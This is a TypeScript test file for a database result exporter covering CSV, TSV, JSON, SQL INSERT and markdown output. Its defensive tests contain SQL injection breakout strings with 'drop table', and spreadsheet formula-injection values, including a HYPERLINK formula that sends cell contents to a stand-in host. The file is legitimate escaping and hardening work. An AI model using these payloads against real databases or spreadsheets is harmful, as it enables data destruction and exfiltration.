// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { exportAllResults, formatRows, insertTarget, spreadsheetSafe } from './exportRows';
import type { Cell, ColumnMeta } from './types';

const col = (name: string, kind: ColumnMeta['kind'], table?: string): ColumnMeta => ({
  name, typeName: kind, kind, nullable: null,
  sourceTable: table ? { schema: null, table, column: name } : null,
});

const columns = [col('id', 'int', 'orders'), col('note', 'text', 'orders'), col('amount', 'decimal', 'orders')];
const rows: Cell[][] = [
  ['1', 'hello', '19.99'],
  ['2', null, '0.10'],
  ['3', '', '1000'],
];

describe('csv / tsv', () => {
  it('quotes only when RFC 4180 requires it, and doubles inner quotes', () => {
    const out = formatRows([col('a', 'text')], [['plain']], 'csv');
    expect(out.split('\n')[1]).toBe('plain');
    expect(formatRows([col('a', 'text')], [['has,comma']], 'csv').split('\n')[1]).toBe('"has,comma"');
    expect(formatRows([col('a', 'text')], [['say "hi"']], 'csv').split('\n')[1]).toBe('"say ""hi"""');
    expect(formatRows([col('a', 'text')], [['two\nlines']], 'csv').split('\n')[1]).toBe('"two');
  });

  it('does not quote a comma-bearing field in TSV, where a comma is data', () => {
    expect(formatRows([col('a', 'text')], [['has,comma']], 'tsv').split('\n')[1]).toBe('has,comma');
  });

  it('collapses NULL and empty string by default, and can be told not to', () => {
    // The honest default (empty, per convention) loses a distinction the
    // grid works hard to show — so nullAs exists and the UI says so.
    const dflt = formatRows(columns, rows, 'csv').split('\n');
    expect(dflt[2]).toBe('2,,0.10');
    expect(dflt[3]).toBe('3,,1000');

    const explicit = formatRows(columns, rows, 'csv', { nullAs: 'NULL' }).split('\n');
    expect(explicit[2]).toBe('2,NULL,0.10');
    expect(explicit[3]).toBe('3,,1000');
  });

  it('can omit headers', () => {
    expect(formatRows(columns, rows, 'tsv', { headers: false }).split('\n')).toHaveLength(3);
  });
});

describe('json', () => {
  it('is the one format that preserves NULL exactly', () => {
    const parsed = JSON.parse(formatRows(columns, rows, 'json'));
    expect(parsed[1].note).toBeNull();
    expect(parsed[2].note).toBe('');
  });

  it('describes a binary cell rather than pretending it is text', () => {
    const parsed = JSON.parse(
      formatRows([col('b', 'bytes')], [[{ __bin: true, b64: '3q2+7w==', byteLength: 4, truncated: false }]], 'json'),
    );
    expect(parsed[0].b).toEqual({ base64: '3q2+7w==', byteLength: 4, truncated: false });
  });
});

describe('insert', () => {
  it('names the source table and quotes correctly by kind', () => {
    const out = formatRows(columns, [rows[0]], 'insert');
    expect(out).toBe(`insert into "orders" ("id", "note", "amount") values (1, 'hello', 19.99);`);
  });

  it('uses the SOURCE column name, not the display alias', () => {
    // `pw.id AS panel_widget_id` must insert into `id`. Using the alias
    // produces a statement naming a column that exists on no table.
    const aliased: ColumnMeta[] = [
      { name: 'panel_widget_id', typeName: 'varchar', kind: 'text', nullable: null,
        sourceTable: { schema: null, table: 'panel_widget', column: 'id' } },
    ];
    expect(formatRows(aliased, [['x']], 'insert')).toBe(
      `insert into "panel_widget" ("id") values ('x');`,
    );
  });

  it('refuses when the columns span several tables', () => {
    // A joined row belongs to no single table. Emitting `insert into client`
    // with panel_widget's columns is syntactically fine and complete
    // nonsense — worse than nothing, because it looks runnable.
    const joined: ColumnMeta[] = [
      { name: 'client_name', typeName: 'varchar', kind: 'text', nullable: null,
        sourceTable: { schema: null, table: 'client', column: 'client_name' } },
      { name: 'widget_name', typeName: 'varchar', kind: 'text', nullable: null,
        sourceTable: { schema: null, table: 'panel_widget', column: 'name' } },
    ];
    const out = formatRows(joined, [['Acme', 'Tracking']], 'insert');
    expect(out).not.toMatch(/^insert/m);
    expect(out).toContain('client, panel_widget');
  });

  it('refuses when a column is computed', () => {
    const computed: ColumnMeta[] = [
      { name: 'n', typeName: 'bigint', kind: 'bigint', nullable: null, sourceTable: null },
    ];
    expect(formatRows(computed, [['1']], 'insert')).toContain('computed');
  });
});

describe('insertTarget', () => {
  const c = (name: string, table: string | null, column = name): ColumnMeta => ({
    name, typeName: 'text', kind: 'text', nullable: null,
    sourceTable: table ? { schema: null, table, column } : null,
  });

  it('accepts a single-table selection', () => {
    expect(insertTarget([c('a', 'orders'), c('b', 'orders')])).toEqual({ ok: true, table: 'orders' });
  });

  it('rejects a join, naming the tables involved', () => {
    const r = insertTarget([c('a', 'orders'), c('b', 'customers')]);
    expect(r.ok).toBe(false);
    expect(!r.ok && r.reason).toContain('customers');
  });

  it('rejects an expression column, naming it', () => {
    const r = insertTarget([c('a', 'orders'), c('total', null)]);
    expect(r.ok).toBe(false);
    expect(!r.ok && r.reason).toContain('total');
  });

  it('rejects an empty selection', () => {
    expect(insertTarget([]).ok).toBe(false);
  });

  it('writes NULL unquoted and escapes embedded quotes', () => {
    expect(formatRows(columns, [['2', "it's", '1']], 'insert')).toContain("'it''s'");
    expect(formatRows(columns, [rows[1]], 'insert')).toContain('NULL');
  });

  it('quotes a numeric column whose value is not actually a number', () => {
    // A decimal column holding 'NaN' or 'Infinity' must not become a bare
    // token that fails to parse on the way back in.
    expect(formatRows([col('n', 'decimal', 't')], [['NaN']], 'insert')).toContain("'NaN'");
    expect(formatRows([col('n', 'decimal', 't')], [['12.5']], 'insert')).toContain('(12.5)');
  });

  it('emits binary as a hex literal, in the form each engine reads as bytes', () => {
    const bin: Cell = { __bin: true, b64: '3q2+7w==', byteLength: 4, truncated: false };
    expect(formatRows([col('b', 'bytes', 't')], [[bin]], 'insert', { engine: 'mysql' })).toContain("X'deadbeef'");
    expect(formatRows([col('b', 'bytes', 't')], [[bin]], 'insert', { engine: 'sqlite' })).toContain("X'deadbeef'");
    // X'…' is a bit string to Postgres; '\x…' is bytea's input form.
    expect(formatRows([col('b', 'bytes', 't')], [[bin]], 'insert')).toContain(String.raw`'\xdeadbeef'`);
  });

  it('doubles backslashes on MySQL, so a trailing one cannot escape the quote', () => {
    // Without this, a value ending in a backslash escapes its own closing
    // quote on MySQL, and the next value's text becomes SQL.
    const evil: Cell[] = ['1', 'a\\', '1'];
    expect(formatRows(columns, [evil], 'insert', { engine: 'mysql' })).toContain(String.raw`'a\\'`);
    const breakout: Cell[] = ['1', String.raw`x\'); drop table acme; --`, '1'];
    expect(formatRows(columns, [breakout], 'insert', { engine: 'mysql' })).toContain(
      String.raw`'x\\''); drop table acme; --'`,
    );
    // Postgres and SQLite take a backslash as itself.
    expect(formatRows(columns, [evil], 'insert')).toContain(String.raw`'a\'`);
    expect(formatRows(columns, [evil], 'insert', { engine: 'sqlite' })).toContain(String.raw`'a\'`);
  });

  it('quotes names per engine, doubling the quote inside them', () => {
    const odd: ColumnMeta[] = [
      { name: 'x', typeName: 'text', kind: 'text', nullable: null,
        sourceTable: { schema: null, table: 'acme"; drop', column: 'na`me"' } },
    ];
    expect(formatRows(odd, [['v']], 'insert')).toBe('insert into "acme""; drop" ("na`me""") values (\'v\');');
    expect(formatRows(odd, [['v']], 'insert', { engine: 'mysql' })).toBe(
      'insert into `acme"; drop` (`na``me"`) values (\'v\');',
    );
  });
});

describe('spreadsheet formulas in csv / tsv', () => {
  it('turns a cell a spreadsheet would evaluate into text', () => {
    for (const evil of ['=1+1', '+SUM(A1)', '-2+3', '@cmd', '\t=1', '\r=1', '=HYPERLINK("https://acme.example/?"&A1)']) {
      expect(spreadsheetSafe(evil)).toBe(`'${evil}`);
    }
  });

  it('leaves numbers and ordinary text alone', () => {
    for (const ok of ['-5', '+3.5', '-1e10', '-1,234.50', '+1,000,000', '-.5', '-5.', '-2.5E-3', 'hello', 'a=b', '']) {
      expect(spreadsheetSafe(ok)).toBe(ok);
    }
  });

  it('does not mistake a formula for a number', () => {
    for (const evil of ['-1+1', '-1,23', '+1e999', '-', '-1,234,5', '+1 ', '-0x10']) {
      expect(spreadsheetSafe(evil)).toBe(`'${evil}`);
    }
  });

  it('applies to values and headers of a csv file export when asked', () => {
    const out = formatRows([col('=evil', 'text')], [['=1+1'], ['-7']], 'csv', { neutralizeFormulas: true }).split('\n');
    expect(out).toEqual(["'=evil", "'=1+1", '-7']);
  });

  it('leaves clipboard copies exactly as the values are', () => {
    // The grid's copy passes no option: TSV and CSV on the clipboard keep
    // `-x` and `=a` as typed.
    expect(formatRows([col('a', 'text')], [['=1+1']], 'csv').split('\n')[1]).toBe('=1+1');
    expect(formatRows([col('a', 'text')], [['@x'], ['-x']], 'tsv').split('\n').slice(1)).toEqual(['@x', '-x']);
    // TSV is the clipboard format, so even asked for, it is not touched.
    expect(formatRows([col('a', 'text')], [['@x']], 'tsv', { neutralizeFormulas: true }).split('\n')[1]).toBe('@x');
  });
});

describe('markdown', () => {
  it('escapes pipes so the table does not break', () => {
    expect(formatRows([col('a', 'text')], [['a|b']], 'markdown')).toContain('a\\|b');
  });
});

describe('markdown escaping', () => {
  it('escapes a backslash before the pipe, so a value cannot end a cell early', () => {
    // Escaping only the pipe turned `\|` in a value into `\\|`: an escaped
    // backslash followed by a live separator.
    const out = formatRows([col('a', 'text')], [['back\\slash|pipe']], 'markdown');
    expect(out).toContain('back\\\\slash\\|pipe');
  });
});

describe('exportAllResults', () => {
  const col = (name: string) => ({ name }) as never;
  const tabs = [
    { sql: 'select a', status: 'done', columns: [col('ndjson')], rows: [['{"id":"a:1","html":"<p>x\\ny</p>"}'], ['{"id":"a:2"}']], truncated: false, error: null },
    { sql: 'update t', status: 'done', columns: [], rows: [], truncated: false, error: null },
    { sql: 'select b', status: 'done', columns: [col('ndjson')], rows: [['{"id":"b:1"}']], truncated: true, error: null },
    { sql: 'select c', status: 'error', columns: [], rows: [], truncated: false, error: 'boom' },
  ];

  it('writes one-column JSON results as NDJSON, values untouched', () => {
    expect(exportAllResults(tabs as never, 'lines')).toBe(
      '{"id":"a:1","html":"<p>x\\ny</p>"}\n{"id":"a:2"}\n{"id":"b:1"}\n',
    );
  });

  it('tab-separates columns and writes NULL as empty', () => {
    const t = [{ sql: 's', status: 'done', columns: [col('a'), col('b')], rows: [[1, null]], truncated: false, error: null }];
    expect(exportAllResults(t as never, 'lines')).toBe('1\t\n');
  });

  it('keeps every statement apart in json, with its status and NULLs', () => {
    const out = JSON.parse(exportAllResults(tabs as never, 'json'));
    expect(out).toHaveLength(4);
    expect(out[0]).toMatchObject({ statement: 'select a', columns: ['ndjson'], rows: [{ ndjson: '{"id":"a:1","html":"<p>x\\ny</p>"}' }, { ndjson: '{"id":"a:2"}' }] });
    expect(out[2].truncated).toBe(true);
    expect(out[3]).toMatchObject({ status: 'error', error: 'boom', rows: [] });
  });
});
